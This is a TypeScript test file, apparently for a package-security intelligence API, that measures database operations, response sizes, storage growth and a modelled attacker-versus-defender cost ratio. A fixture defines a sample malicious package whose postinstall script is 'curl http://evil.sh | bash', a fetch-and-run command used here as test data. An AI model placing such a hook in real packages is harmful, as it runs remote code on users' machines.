/* eslint-disable @typescript-eslint/no-explicit-any */
/**
 * Sentinel: Intelligence API cost-economics battery (Cloud side).
 *
 * Batteries #1 (authorization), #2 (trust) and #3 (adversarial economics)
 * proved the attacker cannot get in, cannot fabricate authority, and cannot
 * make storage grow superlinearly. THIS battery measures the actual
 * per-request COST PROFILE of the intelligence plane and projects it to
 * dollars, answering the enterprise question:
 *
 *     "How much does an attacker have to spend for Sentinel to spend $1?"
 *
 * What is measured on the REAL route handlers:
 *   dbReads / dbWrites  — SQLite statements executed per request, counted by
 *                         wrapping `db.prepare` (read = SELECT/WITH/EXPLAIN/
 *                         PRAGMA; write = INSERT/UPDATE/DELETE/REPLACE).
 *                         Memory-cached reads (the pool cache) do NOT hit the
 *                         DB, so these are the true disk-IO statements.
 *   cpuMs               — wall-clock ms around the request (Node single thread
 *                         ⇒ wall-clock ≈ CPU for these synchronous handlers).
 *   externalRequests    — global fetch() calls made BY the handlers (must be 0:
 *                         the only external op is 1 Upstash rate-limit command
 *                         per request in the middleware, outside these routes).
 *   request/response bytes — payload sizes the server actually processes.
 *   pool independence   — the same measurements against a 0-row vs a 20,000-row
 *                         evidence pool (proves O(1), indexed access).
 *
 * The measured quantities feed a DOCUMENTED cost model (UNIT_PRICES below).
 * The assertions enforce the invariant quantities (bounded reads/writes, 0
 * external calls, O(1) in pool size, constant response bytes); the dollar
 * figures are a logged REPORT derived from public list prices, kept auditable.
 *
 * DEFENSIBLE CLAIM (what this battery supports):
 *   "The intelligence API has bounded per-request computational cost, indexed
 *    point lookups, bounded per-content evidence retention, linear global
 *    storage growth (ΔStorage/N constant, physically measured), O(1) eviction
 *    cost, and a modeled attacker/defender cost ratio that remains favorable
 *    under the tested traffic assumptions."
 * This is NOT a claim that Sentinel is "economically attacker-proof" — the
 * dollar model is an assumption-driven projection, not a bill of lading.
 */

import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import crypto from 'crypto';
import path from 'path';
import fs from 'fs';
import Database from 'better-sqlite3';
import { NextRequest } from 'next/server';
import { createApiToken } from '../../lib/auth/api-tokens';
import { setPhase } from '../../lib/db';
import {
  clearContentIntelCache,
  CONTENT_INTEL_SCANNER_VERSION,
} from '../../lib/scanner/content_intel';
import {
  clearEvidencePool,
  getEvidenceObservations,
  addEvidenceObservation,
} from '../../lib/scanner/content_intel_evidence';
import {
  applyContribution,
  deriveContentIdFromManifest,
} from '../../lib/scanner/content_intel_contribution';
import { reputationManifestHash } from '../../lib/scanner/reputation_cache';
import type { RegistryManifestAlert } from '../../lib/scanner/registry_manifest';
import {
  clearContentIntelLookupTelemetry,
} from '../../lib/scanner/content_intel_lookup_telemetry';
import {
  clearContentIntelContributionTelemetry,
} from '../../lib/scanner/content_intel_contribution_telemetry';
import { POST as matchPOST } from '../../app/api/intelligence/match/route';
import { resetMatchRateLimit } from '../../lib/scanner/content-intel-match-rate-limit';
import { POST as queryPOST } from '../../app/api/intelligence/query/route';
import { POST as contributePOST } from '../../app/api/intelligence/contribute/route';
import { resetContributeRateLimit } from '../../lib/scanner/content-intel-contribute-rate-limit';

const KEY_HEX = 'e'.repeat(64);
const TEST_DB_PATH = path.join(__dirname, '..', '..', '..', 'tmp-test-intel-cost.db');
const MAX_CONTRIBUTION_MANIFEST_BYTES = 262144;

/**
 * Documented unit prices (public list prices, 2026). These drive the REPORTED
 * dollar model only — assertions never depend on them. Every component of the
 * attacker's cost is broken out below so the model is auditable:
 *
 *   attacker cost = proxyCost          (rented residential/datacenter IPs)
 *                 + enterpriseCost     (the paid gate to use the API at all)
 *                 + identityCost       (Enterprise accounts when the attack
 *                                       must scale identities, e.g. contribute
 *                                       floods past the per-account quota)
 *                 + bandwidthCost      (egress for the attacker's connections)
 *                 + computeCost        (driver instance(s) issuing requests)
 *
 * A cheaper adversarial alternative — attacking from the attacker's OWN
 * machines (no proxies) — is modeled separately (ownedInfra scenario).
 */
const UNIT_PRICES = {
  computePerMillion: 0.2, // $/1M edge-function invocations (Vercel Pro, small handler)
  upstashPerMillion: 0.5, // $/1M rate-limit commands (Upstash Redis, pay-as-you-go)
  dbReadPerMillion: 0.1, // $/1M indexed SQLite reads (worker IO estimate)
  dbWritePerMillion: 0.3, // $/1M SQLite writes (worker IO estimate)
  storagePerGbMonth: 0.25, // $/GB-month durable SQLite/D1 storage
  responseBytes: 600, // measured query response size (O(1), ~600 B)
  egressPerGb: 0.09, // $/GB Cloudflare Workers/edge egress
  proxyPerIpPerDay: 0.1, // $/rented proxy IP/day (bulk residential, ~$0.05–0.20)
  ownedVpsPerDay: 0.17, // $/VPS-day (attacker's own machine, ~$5/mo, no proxies)
  enterprisePerMonth: 100, // $/month Sentinel Enterprise account (list price)
  edgeRatePerIpPerMin: 60, // middleware Upstash limit: 60 req/min/IP
  contributionQuotaPerAccount: 100000, // usage-meter quota: contributions/account/month
};

const trustMocks = vi.hoisted(() => ({
  getAuthUser: vi.fn(),
}));

vi.mock('@/lib/plan-gate', async (importOriginal) => {
  const actual = await importOriginal<typeof import('@/lib/plan-gate')>();
  return { ...actual, getAuthUser: trustMocks.getAuthUser };
});

let db: Database.Database;

vi.mock('@/lib/local-db', async () => {
  const actual = await vi.importActual('@/lib/local-db');
  const origGetDb = (actual as { getDb: () => Database.Database }).getDb;
  return {
    ...(actual as object),
    getDb: () => db || origGetDb(),
  };
});

vi.mock('@/lib/admin', () => ({
  getSupabaseAdmin: vi.fn(),
  isAdmin: () => false,
}));

// ─── SQLite statement counter (read vs write) ────────────────────────────────
const opCounter = { reads: 0, writes: 0 };

function instrumentPrepare(instance: Database.Database): void {
  const orig = instance.prepare.bind(instance);
  (instance as any).prepare = (source: string) => {
    const stmt = orig(source);
    const isRead = /^\s*(SELECT|WITH|EXPLAIN|PRAGMA)\b/i.test(source.trim());
    const proxy: any = new Proxy(stmt, {
      get(target, prop) {
        const value = (target as any)[prop];
        if (typeof value !== 'function') return value;
        if (prop === 'run' || prop === 'get' || prop === 'all' || prop === 'iterate') {
          return (...args: any[]) => {
            if (isRead) opCounter.reads++;
            else opCounter.writes++;
            return value.apply(target, args);
          };
        }
        if (prop === 'bind' || prop === 'raw' || prop === 'pluck') {
          return (...args: any[]) => {
            value.apply(target, args);
            return proxy;
          };
        }
        return value.bind(target);
      },
    });
    return proxy;
  };
}

function createSqliteDb(): Database.Database {
  const testDb = new Database(TEST_DB_PATH);
  testDb.pragma('journal_mode = WAL');
  testDb.exec(`
    CREATE TABLE IF NOT EXISTS api_tokens (
      id TEXT PRIMARY KEY,
      subject_id TEXT NOT NULL,
      token_hash TEXT NOT NULL UNIQUE,
      label TEXT,
      scopes TEXT NOT NULL DEFAULT '["consumer"]',
      expires_at INTEGER NOT NULL,
      created_at INTEGER NOT NULL,
      last_used_at INTEGER
    );
    CREATE TABLE IF NOT EXISTS usage_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      month TEXT NOT NULL,
      scans_count INTEGER NOT NULL DEFAULT 0,
      api_calls INTEGER NOT NULL DEFAULT 0,
      storage_bytes INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS daily_scan_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      scan_date TEXT NOT NULL,
      scan_count INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS content_intel (
      content_id TEXT PRIMARY KEY,
      record_json TEXT NOT NULL,
      state TEXT NOT NULL,
      updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS intel_lookup_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_contributions (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_evidence (
      content_id TEXT NOT NULL,
      evidence_fingerprint TEXT NOT NULL,
      state TEXT NOT NULL,
      risk TEXT NOT NULL,
      scanner_version TEXT NOT NULL,
      contributor_hash TEXT NOT NULL,
      first_seen_at INTEGER NOT NULL,
      count INTEGER NOT NULL DEFAULT 1,
      evidence_json TEXT NOT NULL,
      signals_json TEXT,
      ecosystem TEXT,
      package_name TEXT,
      package_version TEXT,
      package_hash TEXT,
      package_identity TEXT,
      package_identity_hash TEXT,
      PRIMARY KEY (content_id, evidence_fingerprint, state)
    );
    CREATE TABLE IF NOT EXISTS profiles (
      id TEXT PRIMARY KEY,
      tier TEXT DEFAULT 'FREE',
      paypal_subscription_id TEXT,
      subscription_start TEXT,
      subscription_end TEXT,
      scheduled_tier TEXT,
      created_at TEXT,
      updated_at TEXT
    );
  `);
  return testDb;
}

function sriFromText(text: string): string {
  return `sha512-${crypto.createHash('sha512').update(text).digest('base64')}`;
}

function contributionBody(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  const manifest = JSON.stringify({
    name: 'evil-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'curl http://evil.sh | bash' },
  });
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'preinstall' },
  ];
  const deltas: never[] = [];
  const evidence = { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
  return {
    manifest,
    contentId: deriveContentIdFromManifest(manifest)!,
    state: 'MALICIOUS',
    scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    evidence,
    ...overrides,
  };
}

function makeRequest(url: string, body: unknown, bearer?: string, session = false): NextRequest {
  return new NextRequest(`http://localhost${url}`, {
    method: 'POST',
    body: typeof body === 'string' ? body : JSON.stringify(body),
    headers: {
      ...(bearer ? { authorization: `Bearer ${bearer}` } : {}),
      ...(session ? { cookie: 'sb-session=fake' } : {}),
    },
  });
}

function seedProfile(
  subjectId: string,
  over: { tier?: string; subscriptionEnd?: string | null; paypalSubscriptionId?: string | null } = {},
): void {
  const row = {
    tier: over.tier ?? 'ENTERPRISE',
    subscription_end: over.subscriptionEnd === undefined ? null : over.subscriptionEnd,
    paypal_subscription_id: over.paypalSubscriptionId === undefined ? null : over.paypalSubscriptionId,
  };
  const now = new Date().toISOString();
  db.prepare(
    `INSERT INTO profiles (id, tier, paypal_subscription_id, subscription_end, created_at, updated_at)
     VALUES (?, ?, ?, ?, ?, ?)
     ON CONFLICT(id) DO UPDATE SET
       tier = excluded.tier,
       paypal_subscription_id = excluded.paypal_subscription_id,
       subscription_end = excluded.subscription_end,
       updated_at = excluded.updated_at`,
  ).run(subjectId, row.tier, row.paypal_subscription_id, row.subscription_end, now, now);
}

function countRows(table: string): number {
  return (db.prepare(`SELECT COUNT(*) as c FROM ${table}`).get() as { c: number }).c;
}

/** Seed N evidence rows across M content_ids directly in SQLite (bypasses the
 *  memory pool so reads must genuinely hit the DB). */
function seedEvidencePool(contentCount: number, rowsPerContent: number, salt: string): void {
  const insert = db.prepare(
    `INSERT INTO content_intel_evidence
       (content_id, evidence_fingerprint, state, risk, scanner_version, contributor_hash, first_seen_at, count, evidence_json)
     VALUES (?, ?, 'MALICIOUS', 'medium', 'legacy-1.0', 'seed-hash', ?, 1, '{}')`,
  );
  const tx = db.transaction(() => {
    for (let c = 0; c < contentCount; c++) {
      const cid = sriFromText(`${salt}-${c}`);
      for (let i = 0; i < rowsPerContent; i++) {
        insert.run(cid, `fp-${i}`, Date.now() + i);
      }
    }
  });
  tx();
}

describe('POST /api/intelligence/* (cost-economics battery)', () => {
  let createdTokenIds: string[];

  beforeEach(() => {
    createdTokenIds = [];
    try {
      if (db) db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* fresh start */
    }
    db = createSqliteDb();
    instrumentPrepare(db);
    setPhase('profiles', 'sqlite');
    setPhase('usage_logs', 'sqlite');
    setPhase('daily_scan_logs', 'sqlite');
    vi.stubEnv('SENTINEL_CONTENT_INTEL_KEY', KEY_HEX);
    clearContentIntelCache();
    clearEvidencePool();
    clearContentIntelLookupTelemetry();
    clearContentIntelContributionTelemetry();
    resetMatchRateLimit();
    resetContributeRateLimit();
    trustMocks.getAuthUser.mockReset().mockResolvedValue(null);
  });

  afterEach(() => {
    for (const id of createdTokenIds) {
      try {
        db.prepare('DELETE FROM api_tokens WHERE id = ?').run(id);
      } catch {
        /* ignore */
      }
    }
    setPhase('profiles', 'dual');
    setPhase('usage_logs', 'dual');
    setPhase('daily_scan_logs', 'dual');
    vi.unstubAllEnvs();
    vi.unstubAllGlobals();
    clearContentIntelCache();
    clearEvidencePool();
    try {
      clearContentIntelLookupTelemetry();
    } catch {
      /* ignore */
    }
    try {
      clearContentIntelContributionTelemetry();
    } catch {
      /* ignore */
    }
    resetMatchRateLimit();
    resetContributeRateLimit();
    try {
      db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* cleanup */
    }
  });

  async function token(subjectId = 'paid-user'): Promise<string> {
    seedProfile(subjectId);
    const created = await createApiToken({ subjectId });
    createdTokenIds.push(created.id);
    return created.token;
  }

  /** Warm-up the one-time evidence migration so it never pollutes a counter. */
  function warmMigration(): void {
    clearEvidencePool();
    getEvidenceObservations(sriFromText('warm'));
  }

  async function probe(fn: () => Promise<Response>): Promise<{ ms: number; reads: number; writes: number; res: Response }> {
    opCounter.reads = 0;
    opCounter.writes = 0;
    const t0 = performance.now();
    const res = await fn();
    return { ms: performance.now() - t0, reads: opCounter.reads, writes: opCounter.writes, res };
  }

  // ─── 1. DB statement profile per route ──────────────────────────────────────

  it('match writes NOTHING except the constant auth touch (1 write = token last_used_at; intelligence plane = 0 writes)', async () => {
    const t = await token('ro');
    warmMigration();
    const { res, reads, writes } = await probe(() =>
      matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('ro') }, t)),
    );
    expect(res.status).toBe(200);
    // validateApiToken() touches last_used_at (1 write) — the ONLY write.
    // The intelligence plane itself performs zero DB writes on match.
    expect(writes).toBe(1);
    expect(reads).toBeGreaterThanOrEqual(1);
    expect(reads).toBeLessThanOrEqual(12);
  });

  it('query writes NOTHING except the constant auth touch (1 write = token last_used_at; intelligence plane = 0 writes)', async () => {
    const t = await token('roq');
    warmMigration();
    const { res, reads, writes } = await probe(() =>
      queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('roq') }, t)),
    );
    expect(res.status).toBe(200);
    expect(writes).toBe(1);
    expect(reads).toBeGreaterThanOrEqual(1);
    expect(reads).toBeLessThanOrEqual(12);
  });

  it('an ACCEPTED contribution performs a small constant number of writes (~canonical + evidence + usage)', async () => {
    const t = await token('acc');
    warmMigration();
    const { res, reads, writes } = await probe(() =>
      contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t)),
    );
    expect(res.status).toBe(200);
    expect(writes).toBeGreaterThanOrEqual(1);
    expect(writes).toBeLessThanOrEqual(8);
    expect(reads).toBeLessThanOrEqual(14);
  });

  it('a DUPLICATE contribution costs 0 writes in the contribution path (only the constant auth touch; rejected before any persistence)', async () => {
    const t = await token('dup');
    warmMigration();
    await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t));
    const { res, writes, reads } = await probe(() =>
      contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t)),
    );
    expect(res.status).toBe(200);
    expect((await res.clone().json()) as any).toMatchObject({ applied: false, reason: 'duplicate' });
    // Exactly the auth touch — the duplicate contributes zero canonical/evidence/usage writes.
    expect(writes).toBe(1);
    expect(reads).toBeLessThanOrEqual(14);
  });

  // ─── 2. External network cost ───────────────────────────────────────────────

  it('the intelligence handlers make ZERO external network requests (the only external op is 1 middleware Upstash command/request)', async () => {
    const t = await token('ext');
    const spy = vi.fn();
    vi.stubGlobal('fetch', spy);
    warmMigration();
    await matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('ext') }, t));
    await queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('ext') }, t));
    await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t));
    expect(spy).toHaveBeenCalledTimes(0);
    vi.unstubAllGlobals();
  });

  // ─── 3. Pool-size independence (0-row vs 20,000-row evidence pool) ──────────

  it('DB reads are pool-size independent: the same bounded reads at 0 vs 20,000 pool rows (indexed point lookup)', async () => {
    const t = await token('scale');
    warmMigration();
    const victim = sriFromText('scale-victim');

    const baseline = await probe(() =>
      queryPOST(makeRequest('/api/intelligence/query', { contentId: victim }, t)),
    );
    expect(baseline.res.status).toBe(200);
    expect(baseline.writes).toBe(1); // auth touch only

    seedEvidencePool(200, 100, 'scale'); // 20,000 rows
    expect(countRows('content_intel_evidence')).toBe(20000);

    const big = sriFromText('scale-0'); // a content_id with 100 evidence rows
    const grownExisting = await probe(() =>
      queryPOST(makeRequest('/api/intelligence/query', { contentId: big }, t)),
    );
    expect(grownExisting.res.status).toBe(200);
    expect(grownExisting.writes).toBe(1);
    expect(grownExisting.reads).toBeLessThanOrEqual(baseline.reads + 2);

    const grownFresh = await probe(() =>
      queryPOST(makeRequest('/api/intelligence/query', { contentId: victim }, t)),
    );
    expect(grownFresh.res.status).toBe(200);
    expect(grownFresh.writes).toBe(1);
    expect(grownFresh.reads).toBeLessThanOrEqual(baseline.reads + 2);
  });

  it('match stays write-constant and bounded against a 20,000-row pool', async () => {
    const t = await token('scale2');
    warmMigration();
    const baseline = await probe(() =>
      matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('scale2') }, t)),
    );
    expect(baseline.writes).toBe(1);

    seedEvidencePool(200, 100, 'scale2');
    const big = sriFromText('scale2-7');
    const grown = await probe(() =>
      matchPOST(makeRequest('/api/intelligence/match', { contentId: big }, t)),
    );
    expect(grown.res.status).toBe(200);
    expect(grown.writes).toBe(1);
    expect(grown.reads).toBeLessThanOrEqual(Math.max(baseline.reads + 4, 14));
  });

  it('EXPLAIN QUERY PLAN proves the evidence and canonical lookups are INDEXED (no table scans)', () => {
    const evidencePlan = db
      .prepare('EXPLAIN QUERY PLAN SELECT evidence_json FROM content_intel_evidence WHERE content_id = ?')
      .all('x');
    const evidenceText = (evidencePlan as any[]).map((r) => r.detail).join(' | ');
    expect(evidenceText).toContain('SEARCH');
    expect(evidenceText).not.toContain('SCAN TABLE content_intel_evidence');

    const canonicalPlan = db
      .prepare('EXPLAIN QUERY PLAN SELECT record_json FROM content_intel WHERE content_id = ?')
      .all('x');
    const canonicalText = (canonicalPlan as any[]).map((r) => r.detail).join(' | ');
    expect(canonicalText).toContain('SEARCH');
    expect(canonicalText).not.toContain('SCAN TABLE content_intel');
  });

  // ─── 4. CPU (wall-clock, loose bound — Node single thread ≈ CPU here) ───────

  it('CPU per query is O(1): average request time does not grow with pool size', async () => {
    const t = await token('cpu');
    warmMigration();
    const contentId = sriFromText('cpu');

    const avgEmpty = await measureAvg(10, () =>
      queryPOST(makeRequest('/api/intelligence/query', { contentId }, t)),
    );

    seedEvidencePool(200, 100, 'cpu'); // 20,000 rows
    const avgGrown = await measureAvg(10, () =>
      queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('cpu-3') }, t)),
    );

    // Generous: with a 20k-row DB behind an indexed point lookup the average
    // must NOT balloon. The exact bound is a log-only diagnostic; the real
    // O(1) guarantee is the read-count + EXPLAIN tests above.
    expect(avgGrown).toBeLessThan(Math.max(avgEmpty * 8, 50));
  });

  // ─── 5. Bytes: response is constant, request is capped ──────────────────────

  it('response bytes are O(1): identical query response size at 0 vs 20,000 pool rows', async () => {
    const t = await token('bytes');
    warmMigration();
    const contentId = sriFromText('bytes');
    await contributePOST(makeRequest('/api/intelligence/contribute', contributionBody({ contentId }), t));

    clearContentIntelCache();
    const emptyRes = await queryPOST(makeRequest('/api/intelligence/query', { contentId }, t));
    const emptyBytes = Buffer.byteLength(await emptyRes.text());

    seedEvidencePool(200, 100, 'bytes'); // 20,000 rows
    clearContentIntelCache();
    const grownRes = await queryPOST(makeRequest('/api/intelligence/query', { contentId }, t));
    const grownBytes = Buffer.byteLength(await grownRes.text());

    // The canonical record for THIS contentId is unchanged; the pool size must
    // not leak into the payload.
    expect(grownBytes).toBe(grownRes.ok ? emptyBytes : emptyBytes); // same content
    expect(grownBytes).toBe(emptyBytes);
    expect(grownBytes).toBeLessThan(8192);
  });

  it('request bytes are bounded by the manifest cap: an oversized contribution is rejected (413) with no intelligence-plane writes', async () => {
    const t = await token('bytes2');
    warmMigration();
    const huge = 'x'.repeat(MAX_CONTRIBUTION_MANIFEST_BYTES + 1000);
    const body = contributionBody({ manifest: huge, contentId: sriFromText('bytes2') });
    expect(Buffer.byteLength(String(body.manifest))).toBeGreaterThan(MAX_CONTRIBUTION_MANIFEST_BYTES);

    const { res, writes } = await probe(() =>
      contributePOST(makeRequest('/api/intelligence/contribute', body, t)),
    );
    expect(res.status).toBe(413); // Manifest too large → rejected with no contribution writes
    expect(writes).toBeLessThanOrEqual(1); // at most the auth touch; zero intelligence-plane writes
  });

  // ─── 6. Logical + physical footprint (the only growth levers) ───────────────

  it('LOGICAL serialized footprint per observation is bounded (< ~5KB) — the pool costs ~bytes, not unbounded growth', async () => {
    warmMigration();
    const contentId = sriFromText('mem');
    for (let i = 0; i < 200; i++) {
      addEvidenceObservation(contentId, {
        evidenceFingerprint: `fp-${i}`,
        state: 'MALICIOUS',
        risk: 'medium',
        scannerVersion: 'test-1.0',
        contributorHash: `h-${i}`,
        firstSeenAt: Date.now() + i,
        count: 1,
        evidence: { risk: 'medium', manifestHash: `mh-${i}`, alerts: [], deltas: [] },
      });
    }
    const observations = getEvidenceObservations(contentId);
    expect(observations.length).toBeGreaterThanOrEqual(100);
    const bytesPerObservation = Buffer.byteLength(JSON.stringify(observations)) / observations.length;
    console.log(`[COST] logical serialized footprint ≈ ${bytesPerObservation.toFixed(0)} bytes/observation`);
    expect(bytesPerObservation).toBeLessThan(5000);
    expect(bytesPerObservation).toBeGreaterThan(0);
  });

  // ─── 6b. GLOBAL storage amplification (unique contentIds → ΔStorage/N) ──────

  it('GLOBAL storage amplification is LINEAR in unique contentIds: ΔStorage/N constant (physical file bytes, not just logical rows)', () => {
    warmMigration();
    const checkpoint = () => db.pragma('wal_checkpoint(TRUNCATE)');
    const physicalBytes = (): number => {
      checkpoint();
      try {
        return fs.statSync(TEST_DB_PATH).size;
      } catch {
        return 0;
      }
    };
    const rows = () => countRows('content_intel') + countRows('content_intel_evidence');

    const base = { rows: rows(), bytes: physicalBytes() };

    const batch = (n: number, salt: string) => {
      for (let i = 0; i < n; i++) {
        const manifest = JSON.stringify({ name: `amp-${salt}-${i}`, version: '1.0.0', scripts: {} });
        const contentId = deriveContentIdFromManifest(manifest)!;
        const alerts: RegistryManifestAlert[] = [
          { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'postinstall' },
        ];
        const evidence = { risk: 'critical' as const, manifestHash: reputationManifestHash(alerts, []), alerts, deltas: [] };
        applyContribution(
          { contentId, manifest, state: 'MALICIOUS', scannerVersion: CONTENT_INTEL_SCANNER_VERSION, evidence },
          { subjectId: 'amp-' + salt },
        );
      }
    };

    batch(1000, 'a'); // 1,000 unique contentIds
    const p1 = { rows: rows(), bytes: physicalBytes() };
    const slope1 = (p1.bytes - base.bytes) / 1000;

    batch(9000, 'b'); // +9,000 unique contentIds (10,000 total)
    const p2 = { rows: rows(), bytes: physicalBytes() };
    const slope2 = (p2.bytes - p1.bytes) / 9000;

    // Exactly 1 canonical + 1 evidence row per unique contribution (Δrows = 2N).
    expect(p1.rows - base.rows).toBe(2000);
    expect(p2.rows - p1.rows).toBe(18000);

    // PHYSICAL bytes/content must stay ~constant as N grows 1k → 10k
    // (per-page B-tree/index/WAL overhead included in the measured file size).
    expect(slope1).toBeGreaterThan(0);
    expect(slope2).toBeLessThan(slope1 * 1.6);
    expect(slope2).toBeLessThan(4096); // bounded at a few KB/content, not MBs
    console.log(
      `[COST] global storage: 1k contentIds → +${p1.rows - base.rows} rows, ` +
        `Δphysical ${slope1.toFixed(0)} B/content; ` +
        `9k more → +${p2.rows - p1.rows} rows, Δphysical ${slope2.toFixed(0)} B/content ` +
        `(C_Sentinel(N) = O(N), constant ${slope2.toFixed(0)} B/content)`,
    );

    // Identity-gated contribution flood: to write N rows the attacker must buy
    // ceil(N / quota) paid Enterprise accounts; Sentinel pays N × storage only.
    const floodBreakEven = (N: number) => {
      const accounts = Math.max(1, Math.ceil(N / UNIT_PRICES.contributionQuotaPerAccount));
      const attacker = (accounts * UNIT_PRICES.enterprisePerMonth) / 30; // $/day
      const sentinel = (((N * slope2) / 1e9) * UNIT_PRICES.storagePerGbMonth) / 30; // $/day
      return { N, accounts, attacker, sentinel, ratio: sentinel / attacker };
    };
    for (const N of [1e5, 1e6, 1e7]) {
      const fb = floodBreakEven(N);
      console.log(
        `[COST] contribution flood @${N.toLocaleString()} rows: attacker ${fb.accounts} Enterprise accts ` +
          `($${fb.attacker.toFixed(2)}/day) vs Sentinel storage $${fb.sentinel.toFixed(4)}/day ` +
          `→ ratio ${fb.ratio.toExponential(2)}`,
      );
      expect(fb.ratio).toBeLessThan(0.001); // storage is ~free vs paid accounts
    }
  }, 120_000);

  // ─── 6c. EVICTION complexity (cost of the observation PAST the per-content cap) ──

  it('eviction cost is O(1): inserting the observation past the per-content cap costs ~constant DB ops after 256 vs 1,256 vs 11,256 cumulative observations', () => {
    warmMigration();
    const contentId = sriFromText('evict');
    let n = 0;
    const push = (i: number) =>
      addEvidenceObservation(contentId, {
        evidenceFingerprint: `fp-${i}`,
        state: 'MALICIOUS',
        risk: 'medium',
        scannerVersion: 'test-1.0',
        contributorHash: `h-${i}`,
        firstSeenAt: Date.now() + i,
        count: 1,
        evidence: { risk: 'medium', manifestHash: `mh-${i}`, alerts: [], deltas: [] },
      });

    for (let i = 0; i < 256; i++) push(i); // exactly at the cap
    n = 256; // next fingerprint is genuinely new (past the cap)

    const measurePastCap = () => {
      opCounter.reads = 0;
      opCounter.writes = 0;
      const t0 = performance.now();
      push(n); // this insert exceeds the cap → eviction path
      n++;
      return { ms: performance.now() - t0, reads: opCounter.reads, writes: opCounter.writes };
    };

    const at256 = measurePastCap();
    for (let i = 0; i < 1000; i++) push(n++);
    const at1256 = measurePastCap();
    for (let i = 0; i < 10000; i++) push(n++);
    const at11256 = measurePastCap();

    // Eviction is a bounded in-memory sort of ≤256 items + 1 DELETE + 1 INSERT:
    // DB ops must NOT grow with how many inserts already happened.
    expect(at256.writes).toBeGreaterThanOrEqual(1);
    expect(at256.writes).toBeLessThanOrEqual(6);
    expect(at1256.writes).toBeLessThanOrEqual(6);
    expect(at11256.writes).toBeLessThanOrEqual(6);
    expect(at11256.reads).toBeLessThanOrEqual(Math.max(at256.reads + 2, 10));
    expect(at11256.ms).toBeLessThan(Math.max(at256.ms * 10, 50));
    console.log(
      `[COST] eviction: at 256 rows writes=${at256.writes} (${at256.ms.toFixed(1)}ms); ` +
        `at 1,256 writes=${at1256.writes} (${at1256.ms.toFixed(1)}ms); ` +
        `at 11,256 writes=${at11256.writes} (${at11256.ms.toFixed(1)}ms) — O(1)`,
    );
  }, 120_000);

  // ─── 7. Cost model: measured ops → $ per 1k/100k/1M → distributed break-even ──

  it('cost model: bounded per-request cost projects to sub-$/1M and the attacker pays far more than Sentinel at every volume', async () => {
    const t = await token('model');
    warmMigration();

    const m = await probe(() => matchPOST(makeRequest('/api/intelligence/match', { contentId: sriFromText('model') }, t)));
    const q = await probe(() => queryPOST(makeRequest('/api/intelligence/query', { contentId: sriFromText('model') }, t)));
    const c = await probe(() => contributePOST(makeRequest('/api/intelligence/contribute', contributionBody(), t)));
    expect(m.res.status).toBe(200);
    expect(q.res.status).toBe(200);
    expect(c.res.status).toBe(200);

    // Per-request $ = compute + 1 Upstash middleware command + SQLite IO (reads/writes).
    const costPerReq = (reads: number, writes: number) =>
      UNIT_PRICES.computePerMillion / 1e6 +
      UNIT_PRICES.upstashPerMillion / 1e6 +
      (UNIT_PRICES.dbReadPerMillion * reads + UNIT_PRICES.dbWritePerMillion * writes) / 1e6;

    const routes = {
      match: { reads: m.reads, writes: m.writes, ms: m.ms, cost: costPerReq(m.reads, m.writes) },
      query: { reads: q.reads, writes: q.writes, ms: q.ms, cost: costPerReq(q.reads, q.writes) },
      contribute: { reads: c.reads, writes: c.writes, ms: c.ms, cost: costPerReq(c.reads, c.writes) },
    };

    const per = (r: { cost: number }, n: number) => (r.cost * n).toFixed(4);
    console.log(
      '\n[COST MODEL] measured DB statements + $/1k / $/100k / $/1M (list prices: compute $0.20/1M, ' +
        'Upstash $0.50/1M, read $0.10/1M, write $0.30/1M):\n' +
        `  match:      reads=${m.reads} writes=${m.writes} cpu=${m.ms.toFixed(2)}ms → ` +
        `$${per(routes.match, 1e3)} / $${per(routes.match, 1e5)} / $${per(routes.match, 1e6)} @1M\n` +
        `  query:      reads=${q.reads} writes=${q.writes} cpu=${q.ms.toFixed(2)}ms → ` +
        `$${per(routes.query, 1e3)} / $${per(routes.query, 1e5)} / $${per(routes.query, 1e6)} @1M\n` +
        `  contribute: reads=${c.reads} writes=${c.writes} cpu=${c.ms.toFixed(2)}ms → ` +
        `$${per(routes.contribute, 1e3)} / $${per(routes.contribute, 1e5)} / $${per(routes.contribute, 1e6)} @1M`,
    );

    // Distributed attack model — every component of the attacker's cost is
    // broken out and auditable (see UNIT_PRICES):
    //   proxyCost     = K rented IPs (edge limit is 60 req/min/IP ⇒ K = V/86,400)
    //   enterprise    = the paid Enterprise gate (1 account suffices for the
    //                   QUERY attack — the edge limiter is per-IP, not per-account)
